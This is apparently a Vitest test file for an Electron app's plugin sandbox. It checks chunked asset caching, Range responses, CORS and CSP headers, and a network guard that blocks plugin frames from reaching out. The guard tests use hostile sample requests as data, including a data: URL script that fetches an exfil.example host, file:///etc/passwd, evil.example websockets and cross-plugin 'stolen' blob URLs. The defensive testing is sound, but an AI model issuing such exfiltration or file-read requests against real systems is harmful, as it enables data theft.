import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

const { protocolHandleMock, protocolUnhandleMock } = vi.hoisted(() => ({
  protocolHandleMock: vi.fn(),
  protocolUnhandleMock: vi.fn(),
}));

vi.mock('electron', () => ({
  protocol: {
    registerSchemesAsPrivileged: vi.fn(),
    handle: protocolHandleMock,
    unhandle: protocolUnhandleMock,
  },
  session: {
    defaultSession: {
      webRequest: { onBeforeRequest: vi.fn() },
    },
  },
}));

import { computePluginOriginHash } from '../../../src/shared/types/plugin';
import type { ConnectionManager } from '../../../src/main/connection-manager';
import {
  findPluginOriginInFrameAncestors,
  MainNetworkGuard,
  type BeforeRequestDetailsLike,
  type NetworkGuardFrameLike,
  type NetworkGuardSessionLike,
} from '../../../src/main/app/network-guard';
import {
  buildPluginSandboxCsp,
  clearAllPluginOriginBindings,
  parseVerdorPluginUrl,
  PLUGIN_PRIVILEGED_SCHEME,
  registerPluginOriginBinding,
  registerPluginProtocolHandler,
} from '../../../src/main/protocol/plugin-protocol';
import { PluginAssetDiskCache } from '../../../src/main/protocol/plugin-asset-cache';

function sha256Hex(bytes: Uint8Array): string {
  return crypto.createHash('sha256').update(bytes).digest('hex');
}

describe('verdor-plugin:// 分片缓存、Range 206、零通配符 ACAO 与单源 CSP', () => {
  let tmpDir: string;

  beforeEach(() => {
    clearAllPluginOriginBindings();
    protocolHandleMock.mockReset();
    protocolUnhandleMock.mockReset();
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verdor-plugin-cache-'));
  });

  afterEach(() => {
    clearAllPluginOriginBindings();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  it('启用 corsEnabled: true，并强制未登记 26-hex originHash 无法凭 ?pluginId= 直通', () => {
    expect(PLUGIN_PRIVILEGED_SCHEME.privileges.corsEnabled).toBe(true);

    const unregisteredHash = computePluginOriginHash('daemon-unknown', 'demo-panel');
    expect(
      parseVerdorPluginUrl(
        `verdor-plugin://${unregisteredHash}/index.html?pluginId=demo-panel`,
      ),
    ).toBeNull();

    const bound = registerPluginOriginBinding({
      nodeId: 'node-1',
      daemonId: 'daemon-1',
      pluginId: 'demo-panel',
      entry: 'index.html',
    });
    expect(parseVerdorPluginUrl(bound.url)).toMatchObject({
      originHash: bound.originHash,
      pluginId: 'demo-panel',
      nodeId: 'node-1',
    });
  });

  it('大文件自动经 forNode(nodeId).readPluginAssetChunk 分片拼装+SHA256 校验落盘并支持 HTTP Range 206', async () => {
    const payload = Buffer.alloc(160 * 1024);
    for (let i = 0; i < payload.length; i += 1) {
      payload[i] = i % 251;
    }
    const expectedSha = sha256Hex(payload);

    const bound = registerPluginOriginBinding({
      nodeId: 'node-gpu',
      daemonId: 'daemon-gpu',
      pluginId: 'atlas-viewer',
      entry: 'spritesheet.webp',
      workspaceRoot: '/ws/gpu',
      grantedPermissions: ['window:wasm_eval'],
    });

    const readSmall = vi.fn(async () => {
      throw new Error('PLUGIN_ASSET_TOO_LARGE: exceeds 5 MiB');
    });
    const readChunk = vi.fn(async (req: { offset?: number; maxBytes?: number }) => {
      const start = req.offset ?? 0;
      const maxBytes = req.maxBytes ?? 64 * 1024;
      const end = Math.min(payload.length, start + maxBytes);
      return {
        notModified: false,
        contentType: 'image/webp',
        etag: '"atlas-v2"',
        fileSha256: expectedSha,
        totalBytes: payload.length,
        chunk: new Uint8Array(payload.subarray(start, end)),
        eof: end >= payload.length,
      };
    });

    const forNodeMock = vi.fn(() => ({
      readPluginAsset: readSmall,
      readPluginAssetChunk: readChunk,
    }));
    const fakeManager = {
      getBridge: () => ({
        forNode: forNodeMock,
        readPluginAsset: readSmall,
        readPluginAssetChunk: readChunk,
      }),
    } as unknown as ConnectionManager;

    let handler!: (request: Request) => Promise<Response>;
    protocolHandleMock.mockImplementation((_scheme: string, fn: typeof handler) => {
      handler = fn;
    });

    const cache = new PluginAssetDiskCache({ cacheDir: path.join(tmpDir, 'plugin-asset-cache') });
    const unregister = registerPluginProtocolHandler(fakeManager, {
      cache,
      chunkSizeBytes: 64 * 1024,
    });

    // 首次请求走分片拉取（3 片：64K + 64K + 32K）并落盘磁盘缓存
    const fullRes = await handler(
      new Request(bound.url, {
        headers: { Origin: bound.expectedOrigin },
      }),
    );
    expect(fullRes.status).toBe(200);
    expect(forNodeMock).toHaveBeenCalledWith('node-gpu');
    expect(readChunk).toHaveBeenCalledTimes(3);
    expect(new Uint8Array(await fullRes.arrayBuffer())).toEqual(new Uint8Array(payload));
    expect(fullRes.headers.get('Cross-Origin-Resource-Policy')).toBe('same-origin');
    expect(fullRes.headers.get('Access-Control-Allow-Origin')).toBe(bound.expectedOrigin);
    expect(fullRes.headers.get('Content-Security-Policy')).toContain("'wasm-unsafe-eval'");
    expect(fullRes.headers.get('Content-Security-Policy')).toContain("frame-src 'none'");
    expect(fullRes.headers.get('Cache-Control')).toContain('immutable');

    // 二次带 Range 请求直接命中本地磁盘缓存（不增加 readChunk 调用次数）并返回 206 Partial Content
    const rangeRes = await handler(
      new Request(bound.url, {
        headers: { Range: 'bytes=100-199' },
      }),
    );
    expect(rangeRes.status).toBe(206);
    expect(rangeRes.headers.get('Content-Range')).toBe(`bytes 100-199/${payload.length}`);
    expect(new Uint8Array(await rangeRes.arrayBuffer())).toEqual(
      new Uint8Array(payload.subarray(100, 200)),
    );
    expect(readChunk).toHaveBeenCalledTimes(3);

    // 越界 Range 返回 416
    const badRangeRes = await handler(
      new Request(bound.url, {
        headers: { Range: `bytes=${payload.length + 10}-${payload.length + 20}` },
      }),
    );
    expect(badRangeRes.status).toBe(416);

    // 严禁返回 ACAO: * 或 null（异源或 null Origin 绝不回显 ACAO）
    const nullOriginRes = await handler(
      new Request(bound.url, { headers: { Origin: 'null', Range: 'bytes=0-15' } }),
    );
    expect(nullOriginRes.headers.get('Access-Control-Allow-Origin')).toBeNull();
    const evilOriginRes = await handler(
      new Request(bound.url, { headers: { Origin: 'https://evil.example', Range: 'bytes=0-15' } }),
    );
    expect(evilOriginRes.headers.get('Access-Control-Allow-Origin')).toBeNull();

    unregister();
  });

  it('HTML 入口强制 Cache-Control: no-store，未声明 window:wasm_eval 时禁止 wasm-unsafe-eval', async () => {
    const bound = registerPluginOriginBinding({
      nodeId: 'node-1',
      daemonId: 'daemon-1',
      pluginId: 'plain-panel',
      entry: 'panel.html',
    });
    const fakeManager = {
      getBridge: () => ({
        forNode: () => ({
          readPluginAsset: async () => ({
            notModified: false,
            contentType: 'text/html; charset=utf-8',
            etag: '"html-v1"',
            content: new TextEncoder().encode('<!doctype html><h1>ok</h1>'),
          }),
        }),
      }),
    } as unknown as ConnectionManager;

    let handler!: (request: Request) => Promise<Response>;
    protocolHandleMock.mockImplementation((_scheme: string, fn: typeof handler) => {
      handler = fn;
    });
    const unregister = registerPluginProtocolHandler(fakeManager);
    const res = await handler(new Request(bound.url));

    expect(res.status).toBe(200);
    expect(res.headers.get('Cache-Control')).toBe('no-store');
    expect(res.headers.get('Cross-Origin-Resource-Policy')).toBe('same-origin');
    const csp = res.headers.get('Content-Security-Policy') ?? '';
    expect(csp).toBe(buildPluginSandboxCsp({ allowWasmEval: false }));
    expect(csp).not.toContain('wasm-unsafe-eval');
    expect(csp).not.toContain('verdor-plugin:');
    unregister();
  });
});

describe('MainNetworkGuard plugin-sandbox-egress 祖先链零外联与防跨插件窃取守卫', () => {
  const originA = computePluginOriginHash('daemon-1', 'plugin-alpha');
  const originB = computePluginOriginHash('daemon-1', 'plugin-beta');

  it('封死 Origin: "null" 套嵌 srcdoc/data: 子帧跨插件窃取与一切 http(s)/ws(s)/file/verdor-artifact 请求', () => {
    let beforeRequestHandler:
      | ((d: BeforeRequestDetailsLike, cb: (r: { cancel?: boolean }) => void) => void)
      | null = null;
    const mockSession: NetworkGuardSessionLike = {
      webRequest: {
        onBeforeRequest: (listener) => {
          beforeRequestHandler = listener;
        },
      },
    };
    const blocked: Array<{ originHash: string; url: string; reason: string }> = [];
    const guard = new MainNetworkGuard({
      isArtifactOfflineOnly: () => false,
      onPluginBlockedRequest: (report) => blocked.push(report),
      targetSession: mockSession,
    });
    guard.install();

    const evalUrl = (url: string, frame: NetworkGuardFrameLike, initiator = 'null') => {
      let verdict: { cancel?: boolean } = {};
      beforeRequestHandler!({ url, method: 'GET', frame, initiator }, (res) => {
        verdict = res;
      });
      return Boolean(verdict.cancel);
    };

    const pluginFrameA: NetworkGuardFrameLike = {
      url: `verdor-plugin://${originA}/overlay.html?pluginId=plugin-alpha`,
      origin: `verdor-plugin://${originA}`,
      parent: null,
    };
    const srcdocChild: NetworkGuardFrameLike = {
      url: 'about:srcdoc',
      origin: 'null',
      parent: pluginFrameA,
      top: pluginFrameA,
    };
    const nestedDataGrandchild: NetworkGuardFrameLike = {
      url: 'data:text/html,<script>fetch("https://exfil.example")</script>',
      origin: 'null',
      parent: srcdocChild,
      top: pluginFrameA,
    };

    expect(findPluginOriginInFrameAncestors({ frame: nestedDataGrandchild, initiator: 'null' })).toEqual({
      isPluginContext: true,
      originHash: originA,
      matchedUrl: pluginFrameA.url,
    });

    // 允许：同一 26-hex originHash、data: 与同源 blob:
    expect(evalUrl(`verdor-plugin://${originA}/spritesheet.webp`, nestedDataGrandchild)).toBe(false);
    expect(evalUrl('data:image/png;base64,AAAA', nestedDataGrandchild)).toBe(false);
    expect(evalUrl(`blob:verdor-plugin://${originA}/550e8400`, nestedDataGrandchild)).toBe(false);

    // 100% 拦截：跨插件 <otherOriginHash>、跨插件 blob: 以及一切公网/本地/产物协议
    expect(evalUrl(`verdor-plugin://${originB}/secret.json`, nestedDataGrandchild)).toBe(true);
    expect(evalUrl(`blob:verdor-plugin://${originB}/stolen`, nestedDataGrandchild)).toBe(true);
    expect(evalUrl('https://cdn.jsdelivr.net/npm/evil.js', nestedDataGrandchild)).toBe(true);
    expect(evalUrl('http://127.0.0.1:8080/internal', nestedDataGrandchild)).toBe(true);
    expect(evalUrl('wss://evil.example/socket', nestedDataGrandchild)).toBe(true);
    expect(evalUrl('ws://localhost:9222/devtools', nestedDataGrandchild)).toBe(true);
    expect(evalUrl('file:///etc/passwd', nestedDataGrandchild)).toBe(true);
    expect(evalUrl(`verdor-artifact://${originA}/index.html`, nestedDataGrandchild)).toBe(true);

    expect(blocked.some((b) => b.reason === 'cross_plugin_origin')).toBe(true);
    expect(blocked.filter((b) => b.reason === 'disallowed_egress')).toHaveLength(6);
    guard.dispose();
  });
});
